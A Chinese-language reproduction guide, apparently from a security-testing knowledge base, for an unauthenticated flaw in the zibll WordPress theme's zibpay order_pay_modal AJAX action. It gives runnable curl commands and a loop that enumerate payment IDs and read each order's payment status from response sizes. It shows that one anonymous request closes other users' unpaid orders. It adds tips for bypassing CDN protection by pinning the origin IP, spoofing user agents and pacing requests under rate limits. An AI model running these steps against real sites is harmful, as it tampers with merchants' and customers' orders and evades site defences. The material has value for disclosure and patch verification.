# 前置条件
1. 目标为 WordPress + 子比主题 zibll 9.x，且启用了 zibpay 支付组件（购物/会员付费）。
2. 零账号、零 Cookie、无 nonce —— `wp_ajax_nopriv_order_pay_modal` 是匿名注册的 action。
3. curl 必须 `-sk --noproxy '*'` 直连；若站被 CDN 前置（Cloudflare 等）可 `--resolve <host>:443:<源站IP>` 钉源站。走平台 mitm 代理会被改写或 TLS EOF（本目标 `--noproxy '*'` 直连源站 IP 可达；走代理反而 000 超时）。
4. 串行 ≥3.4s，避免触发站点频控。

# 源码机理（zibll 9.1）
- `zibpay/functions/ajax.php:773-801`：`order_pay_modal` 全文**无 user_id 比较**。
  `orders_data` 由 `zibpay::get_order_by_payment_id($payment_id)` 只按 payment_id 取。
  渲染函数 `zibpay_get_order_pay_modal_content` 内 `$user_id = get_current_user_id()` 仅用于
  ① 是否显示「立即支付」按钮（L157）② 查积分（L169），**不参与 orders_data 过滤**。
- 对照：同文件 `85-103` 的 `order_details_modal` 有
  `$order['user_id'] != get_current_user_id() && !zib_current_user_can('view_order')` → 「您无权限查看此订单」。
  两者机理不同，不要混为一谈。
- `zibpay_get_payment_pay_over_time()`（`zibpay-functions/zibpay-func.php:1069-1088`）在超时路径直接调
  `zibpay::close_payment()`，后者执行
  `$wpdb->update($wpdb->zibpay_payment, array('status'=>-1), array('id'=>$id,'status'=>0))`
  并逐条 `close_order_single`（`zibpay/class/order-class.php:956-972`）。
  ⇒ **一个只读的匿名读取分支，实际上带了写库副作用。**

# 复现步骤

## ① 基线定标（证明 action 已注册且 handler 真实执行）
```bash
H='https://<target>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=order_pay_modal&payment_id=999999' \
  -o b0.html -w '\n[%{http_code} %{size_download}B]\n'
# 期望：200 / 432B，正文末段 <div class="em12 text-center c-red" style="padding: 30px 0;">支付数据不存在</div>

curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'action=order_pay_modal' \
  -o b1.html -w '\n[%{http_code} %{size_download}B]\n'
# 期望：200 / 423B，文案「参数错误」（无 302、无 Set-Cookie 登录跳转）
```

## ② 枚举 payment_id，靠字节数分桶
```bash
for P in 1 2 3 4 5 10 50 100; do
  curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/wp-admin/admin-ajax.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "action=order_pay_modal&payment_id=$P" -o "p$P.html" \
    -w "payment_id=$P [%{http_code} %{size_download}B]\n"
  sleep 3.5
done
```
判据：
- **432B** 且与基线 `cmp` 逐字节相同 → 该 payment_id **不存在**。
- **444B**，文案精确为「订单已关闭，请重新下单」→ 该 payment 存在且 `status=0`（**未支付**），
  因为该文案在源码里唯一出自 `order_pay_modal` 的 `zibpay_get_payment_pay_over_time()=='over'` 分支
  （`ajax.php:806-812`），而该分支只在 `$payment_data['status']==0` 时才会进入。
- 第三态「订单已支付」→ 已支付单。
⇒ 匿名者据此可判定**任意** payment_id 的存在性与支付状态。

## ③ 状态翻转复核（读接口自带写库）
```bash
sleep 3.5
curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=order_pay_modal&payment_id=2' -o p2b.html -w '\n[%{http_code} %{size_download}B]\n'
```
- 第一次访问：444B「订单已关闭，请重新下单」（`status==0` + 已超时）
- 3.5s 后重放同一 id：**仍是 444B，但文案变为「订单已关闭，请刷新页面」**
  （= 源码 `status=='-1'` 分支，`ajax.php:797-799`）
⇒ 同窗口内 status 由 0 翻为 -1，与 `close_payment()` 的写库语义一致。
本目标 5/5 条（payment_id=2/5/10 等）在同一 3.4~7s 窗口内稳定复现。

# 判据汇总
| 观测 | 含义 |
|---|---|
| 432B「支付数据不存在」 | payment_id 不存在 |
| 444B「订单已关闭，请重新下单」 | 存在、status=0（未支付）、已超时 |
| 444B「订单已关闭，请刷新页面」 | 存在、status=-1（已关闭） |
| 「订单已支付」 | 存在、已支付 |
| 同一 id 前后两次文案 下沉 over→-1 | 本次匿名读取触发了 close_payment 写库 |

# 常见失败原因
1. **404 / 空响应 / 直接返回首页**：目标不是 zibll，或 `admin-ajax.php` 被 WAF 拦；先 GET `/?zibll=1` 或首页源码 grep `zibll` 版本号确认主题。
2. **响应 0 字节或 200 但空**：被 Cloudflare/边缘拦成挑战页；加桌面 UA、降低频率，必要时 `--resolve` 钉源站。
3. **全是 432B**：库表里没有该区间的 payment 记录（小整数段已清空）。换区间或从站内已知订单号反推，别一口气扫大范围（既无必要也容易触发风控）。
4. **看不到翻转**：站点 cron 恰在此窗口关单，属于替代解释；要坐实写副作用，需保证「同一 payment_id 两次访问之间无任何其它请求」仍从 over 翻为 -1（finding 原记录把它列为 observed 而非 confirmed，就是这一点）。
5. **走平台 mitm 代理**：本目标直连源站 IP 可达、代理反而超时，别把「代理不通」当成站点不可达。

# 影响与诚实边界
- 影响：匿名（零 Cookie）可按自增整数 payment_id 判定任意订单存在性与支付状态；单次读取即可把**他人未支付超时单**从 `status=0` 强制写成 `-1`（连带其下 order 记录被关闭），无归属校验、无频控。
- 诚实边界 a：本次未渲染出订单模态框字段，因为库中现存小整数 payment 无一处于「status=0 且未超时」，**不主张** PII/金额/交付区泄露。
- 诚实边界 b：未调用 `submit_order` / `initiate_pay`，未建单、未付款、未导出、未并发；payment_id 取样 8 个即达上限。
- 与 kb#28597（`order_details_modal` 存在性 oracle，438B/426B 两态）的区别：那是**只读**且源码里有 user_id 校验；本条是 `order_pay_modal`，**无归属校验 + 带写库副作用**，不要互相替代。